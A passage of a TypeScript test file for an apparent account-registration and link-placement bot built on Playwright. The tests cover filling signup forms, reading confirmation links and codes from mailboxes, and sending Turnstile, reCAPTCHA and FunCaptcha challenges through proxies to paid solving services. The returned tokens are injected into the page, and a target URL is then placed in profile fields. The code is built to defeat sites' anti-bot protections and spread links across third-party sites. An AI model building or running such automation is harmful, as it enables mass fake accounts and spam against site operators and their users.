    const page = {
      locator: vi.fn(() => locator),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "waitForSelector", selector, timeoutMs: 10_000 }, job, {});

    expect(locator.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 10_000 });
  });

  it("supports an exact CSS locator object for a script marker", async () => {
    const locator = {
      count: vi.fn(async () => 0),
      waitFor: vi.fn(async () => undefined)
    };
    const page = {
      locator: vi.fn(() => locator),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(page as never, "/tmp", {
      action: "waitForSelector",
      selector: { kind: "css", value: "script#ajaxify-data[type='application/json']" },
      timeoutMs: 10_000
    }, job, {});

    expect(locator.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 10_000 });
  });

  it.each([
    "script[src*='/assets/nodebb.min.js'], body",
    "body script[src*='/assets/nodebb.min.js']",
    "div > script[src*='/assets/nodebb.min.js']",
    "script[src*='/assets/unrelated.js']"
  ])("does not weaken compound marker selector visibility for %s", async (selector) => {
    const locator = {
      count: vi.fn(async () => 0),
      waitFor: vi.fn(async () => undefined)
    };
    const page = {
      locator: vi.fn(() => locator),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "waitForSelector", selector, timeoutMs: 10_000 }, job, {});

    expect(locator.waitFor).toHaveBeenCalledWith({ state: "visible", timeout: 10_000 });
  });

  it("dismisses an exact Funding Choices consent overlay before waiting for a hidden form", async () => {
    const consent = {
      isVisible: vi.fn(async () => true),
      click: vi.fn(async () => undefined)
    };
    const consentCollection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => consent)
    };
    const emptyCollection = {
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const form = {
      count: vi.fn(async () => 0),
      waitFor: vi.fn(async () => undefined)
    };
    const page = {
      locator: vi.fn((selector: string) => selector === "button.fc-cta-consent"
        ? consentCollection
        : selector === "form#register"
          ? form
          : emptyCollection),
      evaluate: vi.fn(async () => false)
    };

    await runPlaywrightStep(page as never, "/tmp", {
      action: "waitForSelector",
      selector: "form#register",
      timeoutMs: 10_000
    }, job, {});

    expect(consent.click).toHaveBeenCalledTimes(1);
    expect(form.waitFor).toHaveBeenCalledWith({ state: "visible", timeout: 10_000 });
  });

  it("checks hidden checkbox inputs through DOM fallback", async () => {
    const attached = {
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => undefined)
    };
    const hidden = {
      isVisible: vi.fn(async () => false)
    };
    const collection = {
      first: vi.fn(() => attached),
      count: vi.fn(async () => 1),
      nth: vi.fn(() => hidden)
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "check", selector: "input[name='accept_terms']", checked: true }, job, {});

    expect(attached.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 30_000 });
    expect(attached.evaluate).toHaveBeenCalledWith(expect.any(Function), true);
  });

  it("checks radio inputs through the same check action", async () => {
    const radio = {
      waitFor: vi.fn(async () => undefined),
      isVisible: vi.fn(async () => false),
      evaluate: vi.fn(async (callback: unknown, value?: boolean) => (value === undefined ? true : undefined))
    };
    const collection = {
      first: vi.fn(() => radio),
      count: vi.fn(async () => 1),
      nth: vi.fn(() => radio)
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "check", selector: "input[type='radio'][name='gender']", checked: true }, job, {});

    expect(radio.evaluate).toHaveBeenCalledWith(expect.any(Function), true);
  });

  it("falls back to DOM checkbox events when visible setChecked is blocked", async () => {
    const attached = {
      waitFor: vi.fn(async () => undefined),
      evaluate: vi.fn(async () => undefined)
    };
    const visible = {
      isVisible: vi.fn(async () => true),
      setChecked: vi.fn(async () => {
        throw new Error("intercepted");
      })
    };
    const collection = {
      first: vi.fn(() => attached),
      count: vi.fn(async () => 1),
      nth: vi.fn(() => visible)
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "check", selector: "input[name='accept_terms']", checked: true }, job, {});

    expect(visible.setChecked).toHaveBeenCalledWith(true, { timeout: 3_000 });
    expect(attached.evaluate).toHaveBeenCalledWith(expect.any(Function), true);
  });

  it("checks the checkbox input when hidden same-name fields are matched first", async () => {
    const hidden = {
      waitFor: vi.fn(async () => undefined),
      isVisible: vi.fn(async () => false),
      evaluate: vi.fn(async (callback: unknown, value?: boolean) => (value === undefined ? false : undefined))
    };
    const checkbox = {
      isVisible: vi.fn(async () => false),
      evaluate: vi.fn(async (callback: unknown, value?: boolean) => (value === undefined ? true : undefined))
    };
    const collection = {
      first: vi.fn(() => hidden),
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? hidden : checkbox))
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "check", selector: "input[name='user[terms_of_service]']", checked: true }, job, {});

    expect(hidden.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 30_000 });
    expect(checkbox.evaluate).toHaveBeenCalledWith(expect.any(Function), true);
  });

  it("waits for email confirmation links and can open them", async () => {
    const state: PlaywrightStepState = {};
    const page = { goto: vi.fn(async () => undefined) };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@rambler.ru", provider: "rambler.ru", password: "secret" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "waitForEmailLink", urlContains: "{{siteDomain}}/confirm", subjectContains: "Confirm", saveAs: "emailLink", open: true },
      emailJob,
      state,
      { remainingMs: 180_000 }
    );

    expect(waitForMagicLink).toHaveBeenCalledWith(
      expect.objectContaining({
        account: expect.objectContaining({ email: "tester@rambler.ru", password: "secret" }),
        urlContains: "site.example/confirm",
        subjectContains: "Confirm"
      })
    );
    expect(state.emailLink).toBe("https://site.example/confirm?token=abc");
    expect(page.goto).toHaveBeenCalledWith("https://site.example/confirm?token=abc", expect.objectContaining({ waitUntil: "domcontentloaded" }));
  });

  it("fills a newly delivered e-mail verification code without storing it in scenario state", async () => {
    vi.mocked(waitForVerificationCode).mockResolvedValueOnce("483921");
    const input = { isVisible: vi.fn(async () => true), fill: vi.fn(async () => undefined) };
    const page = {
      locator: vi.fn(() => ({ count: vi.fn(async () => 1), nth: vi.fn(() => input) }))
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@rambler.ru", provider: "rambler.ru", password: "secret" }
    } satisfies WorkerJobPayload;
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillEmailVerificationCode", selector: "input[name='code']", fromContains: "{{siteDomain}}", lookbackMs: 300_000 },
      emailJob,
      state,
      { remainingMs: 180_000 }
    );

    expect(waitForVerificationCode).toHaveBeenCalledWith(expect.objectContaining({
      account: expect.objectContaining({ email: "tester@rambler.ru" }),
      fromContains: "site.example"
    }));
    expect(input.fill).toHaveBeenCalledWith("483921");
    expect(state).toEqual({});
  });

  it("opens optional email confirmation links when they are available", async () => {
    const state: PlaywrightStepState = {};
    const page = { goto: vi.fn(async () => undefined) };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@rambler.ru", provider: "rambler.ru", password: "secret" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "openEmailLinkIfAvailable", urlContains: "{{siteDomain}}", saveAs: "emailLink", open: true, timeoutMs: 30_000 },
      emailJob,
      state,
      { remainingMs: 180_000 }
    );

    expect(waitForMagicLink).toHaveBeenCalledWith(
      expect.objectContaining({
        account: expect.objectContaining({ email: "tester@rambler.ru", password: "secret" }),
        urlContains: "site.example"
      })
    );
    expect(state.emailLink).toBe("https://site.example/confirm?token=abc");
    expect(page.goto).toHaveBeenCalledWith("https://site.example/confirm?token=abc", expect.objectContaining({ waitUntil: "domcontentloaded" }));
  });

  it("allows same-site http/www confirmation links only for e-mail navigation", async () => {
    vi.mocked(waitForMagicLink).mockResolvedValueOnce("http://www.site.example/confirm?token=abc");
    const state: PlaywrightStepState = {};
    const page = { goto: vi.fn(async () => undefined) };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@rambler.ru", provider: "rambler.ru", password: "secret" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "openEmailLinkIfAvailable", urlContains: "{{siteDomain}}", saveAs: "emailLink", open: true, timeoutMs: 30_000 },
      emailJob,
      state,
      { remainingMs: 180_000 }
    );

    expect(state.emailLink).toBe("http://www.site.example/confirm?token=abc");
    expect(page.goto).toHaveBeenCalledWith("http://www.site.example/confirm?token=abc", expect.objectContaining({ waitUntil: "domcontentloaded" }));

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "goto", url: "http://www.site.example/confirm?token=abc" },
        emailJob,
        {},
        { remainingMs: 180_000 }
      )
    ).rejects.toMatchObject({
      message: "Scenario navigation target is outside the configured HTTPS site scope"
    });
  });

  it("continues optional email confirmation steps when no link arrives", async () => {
    vi.mocked(waitForMagicLink).mockRejectedValueOnce(new Error("Magic link not found before timeout"));
    const state: PlaywrightStepState = {};
    const page = { goto: vi.fn(async () => undefined) };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@rambler.ru", provider: "rambler.ru", password: "secret" }
    } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "openEmailLinkIfAvailable", urlContains: "{{siteDomain}}", saveAs: "emailLink", open: true, timeoutMs: 30_000 },
        emailJob,
        state,
        { remainingMs: 180_000 }
      )
    ).resolves.toBeUndefined();

    expect(state.emailLink).toBeUndefined();
    expect(page.goto).not.toHaveBeenCalled();
  });

  it("accepts exact WoWonder onboarding reached from an activation e-mail", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/start-up"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        validationMessages: [],
        invalidFields: []
      }))
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@rambler.ru", provider: "rambler.ru", password: "secret" }
    } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "completeWoWonderEmailActivation", activationPath: "/user-activation" },
        emailJob,
        { emailLink: "https://site.example/index.php?link1=activate" },
        { remainingMs: 180_000 }
      )
    ).resolves.toBeUndefined();
  });

  it("fails email confirmation steps without an assigned email password", async () => {
    await expect(runPlaywrightStep({} as never, "/tmp", { action: "waitForEmailLink", urlContains: "confirm" }, job, {})).rejects.toMatchObject({
      errorType: "auth",
      retryable: false,
      context: { emailStatus: "available" }
    } satisfies Partial<PlaywrightStepError>);
  });

  it("marks assigned email accounts failed when IMAP access fails", async () => {
    vi.mocked(waitForMagicLink).mockRejectedValueOnce(new Error("Command failed"));
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "tester@outlook.com", provider: "outlook.com", password: "secret" }
    } satisfies WorkerJobPayload;

    await expect(runPlaywrightStep({} as never, "/tmp", { action: "waitForEmailLink", urlContains: "confirm" }, emailJob, {})).rejects.toMatchObject({
      errorType: "auth",
      retryable: false,
      context: { emailStatus: "failed" }
    } satisfies Partial<PlaywrightStepError>);
  });

  it("solves Turnstile and injects the provider token into the response field", async () => {
    const page = {
      url: () => "https://site.example/signup",
      evaluate: vi.fn(async (callback: unknown, arg: unknown) => {
        const source = String(callback);
        if (source.includes("data-sitekey")) return { kind: "turnstile", siteKey: "site-key-123", action: "register" };
        if (source.includes("navigator.userAgent")) return "Mozilla/5.0 (Windows NT 10.0; Win64; x64)";
        if (source.includes("cf-turnstile-response")) return undefined;
        throw new Error(`Unexpected evaluate call: ${source.slice(0, 80)} ${JSON.stringify(arg)}`);
      })
    };

    const captchaJob = {
      ...job,
      proxy: { id: "proxy-1", protocol: "http", host: "192.0.2.20", port: 8080, username: "proxy-user", password: "proxy-pass" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "solveTurnstile", siteKeySelector: ".cf-turnstile", timeoutMs: 120_000 },
      captchaJob,
      {},
      { remainingMs: 180_000 },
      { capMonsterApiKey: "key", capMonsterBaseUrl: "https://api.capmonster.cloud" }
    );

    expect(solveTurnstile).toHaveBeenCalledWith(
      expect.objectContaining({
        websiteURL: "https://site.example/signup",
        websiteKey: "site-key-123",
        action: "register",
        userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        proxy: expect.objectContaining({ protocol: "http", host: "192.0.2.20", port: 8080 })
      }),
      expect.objectContaining({ capMonsterApiKey: "key" })
    );
    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), expect.objectContaining({ value: "captcha-token" }));
    const injectionCall = page.evaluate.mock.calls.find(([, arg]) => Boolean(arg && typeof arg === "object" && "captchaKind" in arg));
    expect(injectionCall?.[1]).toEqual(expect.objectContaining({ captchaKind: "turnstile", value: "captcha-token" }));
    expect(String(injectionCall?.[0])).toContain("turnstile.getResponse");
  });

  it("submits a form directly and waits for the public URL navigation", async () => {
    const form = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn(async (_callback: unknown) => undefined)
    };
    const page = {
      url: vi.fn(() => "https://linkpage-fixture-a.example/submit"),
      locator: vi.fn(() => ({
        count: vi.fn(async () => 1),
        nth: vi.fn(() => form)
      })),
      waitForTimeout: vi.fn(async () => undefined),
      waitForURL: vi.fn(async (predicate: (url: URL) => boolean) => {
        expect(predicate(new URL("https://linkpage-fixture-a.example/example"))).toBe(true);
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "submitForm", selector: "#submitform", timeoutMs: 20_000 },
      { ...job, site: { ...job.site, domain: "linkpage-fixture-a.example", url: "https://linkpage-fixture-a.example/" } },
      {},
      { remainingMs: 30_000 }
    );

    expect(form.evaluate).toHaveBeenCalledTimes(2);
    expect(String(form.evaluate.mock.calls[1]?.[0])).toContain("HTMLFormElement.prototype.submit.call");
    expect(page.waitForURL).toHaveBeenCalledOnce();
  });

  it("auto-discovers reCAPTCHA and injects the provider token into the response field", async () => {
    vi.mocked(solveCaptcha).mockClear();
    const page = {
      url: () => "https://site.example/signup",
      evaluate: vi.fn(async (callback: unknown, arg: unknown) => {
        const source = String(callback);
        if (source.includes("recaptcha_v2")) {
          return {
            kind: "recaptcha_v2",
            siteKey: "recaptcha-key-123",
            isInvisible: true,
            recaptchaDataSValue: "fresh-data-s"
          };
        }
        if (source.includes("navigator.userAgent")) return "Mozilla/5.0 (Windows NT 10.0; Win64; x64)";
        if (source.includes("g-recaptcha-response")) return undefined;
        throw new Error(`Unexpected evaluate call: ${source.slice(0, 80)} ${JSON.stringify(arg)}`);
      }),
      context: vi.fn(() => ({
        cookies: vi.fn(async () => [
          { name: "session", value: "captcha-session" },
          { name: "unsafe", value: "line\r\nbreak" }
        ])
      }))
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "solveCaptcha", siteKeySelector: ".g-recaptcha", provider: "capguru", timeoutMs: 120_000 },
      job,
      {},
      { remainingMs: 180_000 },
      { capGuruApiKey: "key", capGuruBaseUrl: "https://api.cap.guru" }
    );

    expect(solveCaptcha).toHaveBeenCalledWith(
      expect.objectContaining({
        kind: "recaptcha_v2",
        provider: "capguru",
        websiteURL: "https://site.example/signup",
        websiteKey: "recaptcha-key-123",
        isInvisible: true,
        recaptchaDataSValue: "fresh-data-s",
        cookies: "session=captcha-session"
      }),
      expect.objectContaining({ capGuruApiKey: "key" })
    );
    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), expect.objectContaining({ captchaKind: "recaptcha_v2", value: "captcha-token" }));
    expect(String(page.evaluate.mock.calls.at(-1)?.[0])).toContain("getResponse");
    expect(String(page.evaluate.mock.calls.at(-1)?.[0])).not.toContain("data-callback");
    expect(String(page.evaluate.mock.calls.at(-1)?.[0])).not.toContain("dispatchEvent");
    expect(page.evaluate.mock.calls.at(-1)?.[1]).not.toHaveProperty("websiteKey");
  });

  it("passes discovered reCAPTCHA v3 action and enterprise mode to the provider", async () => {
    vi.mocked(solveCaptcha).mockClear();
    const page = {
      url: () => "https://site.example/signup",
      evaluate: vi.fn(async (callback: unknown) => {
        const source = String(callback);
        if (source.includes("findV3Challenge")) {
          return { kind: "recaptcha_v3", siteKey: "v3-key", action: "register", isEnterprise: true };
        }
        if (source.includes("navigator.userAgent")) return "Mozilla/5.0";
        if (source.includes("g-recaptcha-response")) return undefined;
        throw new Error(`Unexpected evaluate call: ${source.slice(0, 80)}`);
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "solveCaptcha", provider: "capmonster", optional: true, timeoutMs: 120_000 },
      job,
      {},
      { remainingMs: 180_000 },
      { capMonsterApiKey: "key" }
    );

    expect(solveCaptcha).toHaveBeenCalledWith(
      expect.objectContaining({
        kind: "recaptcha_v3",
        websiteKey: "v3-key",
        action: "register",
        minScore: 0.3,
        isEnterprise: true
      }),
      expect.objectContaining({ capMonsterApiKey: "key" })
    );
    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), expect.objectContaining({ captchaKind: "recaptcha_v3", value: "captcha-token" }));
  });

  it("skips optional CAPTCHA solve steps when no challenge is present", async () => {
    vi.mocked(solveCaptcha).mockClear();
    const page = {
      url: () => "https://site.example/signup",
      evaluate: vi.fn(async (callback: unknown) => {
        const source = String(callback);
        if (source.includes("recaptcha_v2")) return null;
        throw new Error(`Unexpected evaluate call: ${source.slice(0, 80)}`);
      })
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "solveCaptcha", siteKeySelector: ".g-recaptcha", provider: "capmonster", timeoutMs: 120_000, optional: true },
        job,
        {},
        { remainingMs: 180_000 },
        { capMonsterApiKey: "key", capMonsterBaseUrl: "https://api.capmonster.cloud" }
      )
    ).resolves.toBeUndefined();

    expect(solveCaptcha).not.toHaveBeenCalled();
    expect(page.evaluate).toHaveBeenCalledTimes(1);
  });

  it("captures and fills an image-to-text CAPTCHA", async () => {
    vi.mocked(solveCaptcha).mockClear();
    const image = {
      isVisible: vi.fn(async () => true),
      screenshot: vi.fn(async () => Buffer.from("png-image"))
    };
    const response = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async () => undefined)
    };
    const page = {
      url: () => "https://forum.example/profile.php?mode=register",
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const target = selector.includes("mode=confirm") ? image : response;
        return {
          count: vi.fn(async () => 1),
          nth: vi.fn(() => target)
        };
      })
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "solveImageCaptcha",
        imageSelector: "img[src*='mode=confirm']",
        responseSelector: "input[name='confirm_code']",
        provider: "capmonster",
        timeoutMs: 120_000
      },
      { ...job, site: { ...job.site, domain: "forum.example", url: "https://forum.example/" } },
      {},
      { remainingMs: 180_000 },
      { capMonsterApiKey: "key" }
    );

    expect(solveCaptcha).toHaveBeenCalledWith(
      expect.objectContaining({
        kind: "image_to_text",
        imageBase64: Buffer.from("png-image").toString("base64"),
        provider: "capmonster"
      }),
      expect.objectContaining({ capMonsterApiKey: "key" })
    );
    expect(response.fill).toHaveBeenCalledWith("captcha-token");
  });

  it("routes one exact extended CAPTCHA through detection, typed solve and application without claiming server acceptance", async () => {
    vi.mocked(solveCaptcha).mockClear();
    vi.mocked(detectExtendedCaptchaChallenge).mockResolvedValue({
      kind: "funcaptcha",
      observedUrl: "https://site.example/signup",
      expectedOrigin: "https://site.example",
      fingerprint: "1234567890abcdef",
      websitePublicKey: "arkose-public-key",
      formSelector: "form#signup",
      responseSelector: "form#signup input[name='fc-token']"
    });
    vi.mocked(buildExtendedCaptchaSolveInput).mockResolvedValue({
      kind: "funcaptcha",
      websiteURL: "https://site.example/signup",
      websitePublicKey: "arkose-public-key"
    });
    vi.mocked(applyExtendedCaptchaSolution).mockResolvedValue({
      kind: "funcaptcha",
      applied: true,
      method: "token_field",
      fieldNames: ["fc-token"],
      currentUrl: "https://site.example/signup"
    });
    const page = { url: () => "https://site.example/signup" };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "solveExtendedCaptcha", kind: "funcaptcha", provider: "capmonster", timeoutMs: 120_000 },
      job,
      state,
      { remainingMs: 180_000 },
      { capMonsterApiKey: "key" }
    );

    expect(detectExtendedCaptchaChallenge).toHaveBeenCalledWith(page, {
      expectedOrigin: "https://site.example",
      expectedKind: "funcaptcha"
    });
    expect(solveCaptcha).toHaveBeenCalledWith(expect.objectContaining({ kind: "funcaptcha", websitePublicKey: "arkose-public-key" }), expect.any(Object));
    expect(applyExtendedCaptchaSolution).toHaveBeenCalledOnce();
    expect(state.captchaApplicationAt).toEqual(expect.any(Number));
    // Legacy outcome diagnostics use captchaSolvedAt to mean that a provider
    // result was applied, not that the remote server accepted it.
    expect(state.captchaSolvedAt).toBe(state.captchaApplicationAt);
  });

  it("skips an optional image CAPTCHA when the exact image is absent", async () => {
    vi.mocked(solveCaptcha).mockClear();
    const page = {
      url: () => "https://site.example/index.php?do=register",
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn(() => ({ count: vi.fn(async () => 0), nth: vi.fn() }))
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "solveImageCaptcha",
        imageSelector: "img[src*='antibot.php']",
        responseSelector: "input[name='sec_code']",
        optional: true,
        timeoutMs: 250
      },
      job,
      {},
      { remainingMs: 1_000 },
      { capMonsterApiKey: "key" }
    )).resolves.toBeUndefined();
    expect(solveCaptcha).not.toHaveBeenCalled();
  });

  it("discovers and fills profile placement fields at runtime", async () => {
    let currentUrl = "https://site.example/dashboard";
    const fills: Array<{ selector: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isVisibleSelector = () => {
          const onProfilePage = currentUrl === "https://site.example/settings/profile";
          const isProfileField = selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button");
          return onProfilePage && isProfileField;
        };
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => 1),
          isVisible: vi.fn(async () => isVisibleSelector()),
          evaluateAll: vi.fn(async () => ["https://site.example/settings/profile"]),
          waitFor: vi.fn(async () => {
            if (isVisibleSelector()) return undefined;
            throw new Error("not visible");
          }),
          evaluate: vi.fn(async () => {
            if (selector.includes("input[type='url']")) return { tag: "input", inputType: "url", contentEditable: false };
            return { tag: "textarea", inputType: "", contentEditable: false };
          }),
          fill: vi.fn(async (value: string) => {
            fills.push({ selector, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(page.goto).toHaveBeenCalledWith("https://site.example/settings/profile", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ value: "Profile description" }),
        expect.objectContaining({ value: "https://target.example/page?x=1 2" })
      ])
    );
    expect(state.profileUrl).toBe("https://site.example/settings/profile");
    expect(state.placedUrl).toBe("https://site.example/settings/profile");
  });

  it("does not treat a site search form as a profile placement form", async () => {
    let currentUrl = "https://site.example/search?searchtext=profile";
    const fills: Array<{ url: string; value: string }> = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isProfileField = selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button");
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => (selector === "body" || selector === "a[href]" || isProfileField ? 1 : 0)),
          isVisible: vi.fn(async () => isProfileField && (currentUrl.includes("/search") || currentUrl.endsWith("/settings/profile"))),
          evaluateAll: vi.fn(async () => (currentUrl.includes("/search") ? ["https://site.example/settings/profile"] : [])),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () =>
            selector.includes("input[type='url']")
              ? { tag: "input", inputType: "url", contentEditable: false }
              : { tag: "textarea", inputType: "", contentEditable: false }
          ),
          fill: vi.fn(async (value: string) => {
            fills.push({ url: currentUrl, value });
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "discoverAndFillProfilePlacement", descriptionValue: "{{description}}", linkValue: "{{plainUrl}}", timeoutMs: 10_000 },
      job,
      state
    );

    expect(fills.length).toBeGreaterThan(0);
    expect(fills.every((fill) => fill.url === "https://site.example/settings/profile")).toBe(true);
    expect(state.placedUrl).toBe("https://site.example/settings/profile");
  });

  it("does not follow placement instructions into a search form", async () => {
    let currentUrl = "https://site.example/dashboard";
    const searchUrl = "https://site.example/search?searchtext=profile";
    const profileUrl = "https://site.example/settings/profile";
    const fills: string[] = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isProfileField = selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button");
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => (selector === "body" || isProfileField ? 1 : 0)),
          isVisible: vi.fn(async () => isProfileField && (currentUrl === searchUrl || currentUrl === profileUrl)),
          evaluateAll: vi.fn(async () => []),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () =>
            selector.includes("input[type='url']")
              ? { tag: "input", inputType: "url", contentEditable: false }
              : { tag: "textarea", inputType: "", contentEditable: false }
          ),
          fill: vi.fn(async () => {
            fills.push(currentUrl);
          }),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "followPlacementInstructions",
        recipe: { placementType: "profile", submitUrls: [searchUrl], submitPaths: ["/settings/profile"] },
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000,
        fallbackToProfileDiscovery: true
      },
      job,
      state
    );

    expect(fills.length).toBeGreaterThan(0);
    expect(fills.every((url) => url === profileUrl)).toBe(true);
    expect(state.placedUrl).toBe(profileUrl);
  });

  it("keeps recipe avoid paths during fallback profile discovery", async () => {
    let currentUrl = "https://site.example/dashboard";
    const contactUrl = "https://site.example/contact";
    const profileUrl = "https://site.example/settings/profile";
    const fills: string[] = [];
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      evaluate: vi.fn(async () => false),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isProfileField = selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button");
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => (selector === "body" || isProfileField ? 1 : 0)),
          isVisible: vi.fn(async () => isProfileField && currentUrl === profileUrl),
          evaluateAll: vi.fn(async (_callback: unknown, input?: unknown) =>
            selector === "a[href]" && input === undefined && currentUrl === "https://site.example/dashboard"
              ? [contactUrl, profileUrl]
              : []
          ),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () =>
            selector.includes("input[type='url']")
              ? { tag: "input", inputType: "url", contentEditable: false }
              : { tag: "textarea", inputType: "", contentEditable: false }
          ),
          fill: vi.fn(async () => fills.push(currentUrl)),
          click: vi.fn(async () => undefined)
        };
        return locator;
      })
    };
    const state: PlaywrightStepState = {};

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "followPlacementInstructions",
        recipe: { placementType: "profile", avoidPaths: ["/contact"] },
        descriptionValue: "{{description}}",
        linkValue: "{{plainUrl}}",
        timeoutMs: 10_000,
        fallbackToProfileDiscovery: true
      },
      job,
      state
    );

    expect(page.goto).not.toHaveBeenCalledWith(contactUrl, expect.anything());
    expect(page.goto).toHaveBeenCalledWith(profileUrl, expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(fills.length).toBeGreaterThan(0);
    expect(state.placedUrl).toBe(profileUrl);
  });

  it("reserves time for profile discovery after a slow instruction candidate", async () => {
    let currentUrl = "https://site.example/dashboard";
    let now = 10_000;
    let slowVisited = false;
    const slowUrl = "https://site.example/unresolved-placement";
    const profileUrl = "https://site.example/settings/profile";
    const fills: string[] = [];
    const nowSpy = vi.spyOn(Date, "now").mockImplementation(() => now);
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
        if (url === slowUrl) {
          slowVisited = true;
          now += 600;
        }
      }),
      waitForTimeout: vi.fn(async () => undefined),
      locator: vi.fn((selector: string) => {
        const isProfileField = selector.includes("textarea") || selector.includes("input[type='url']") || selector.includes("button");
        const locator = {
          first: () => locator,
          nth: () => locator,
          count: vi.fn(async () => (selector === "body" || isProfileField ? 1 : 0)),
          isVisible: vi.fn(async () => isProfileField && currentUrl === profileUrl),
          evaluateAll: vi.fn(async () => (slowVisited && currentUrl === "https://site.example/dashboard" ? [profileUrl] : [])),
          waitFor: vi.fn(async () => undefined),
          evaluate: vi.fn(async () =>
            selector.includes("input[type='url']")
              ? { tag: "input", inputType: "url", contentEditable: false }
              : { tag: "textarea", inputType: "", contentEditable: false }
          ),
          fill: vi.fn(async () => fills.push(currentUrl)),
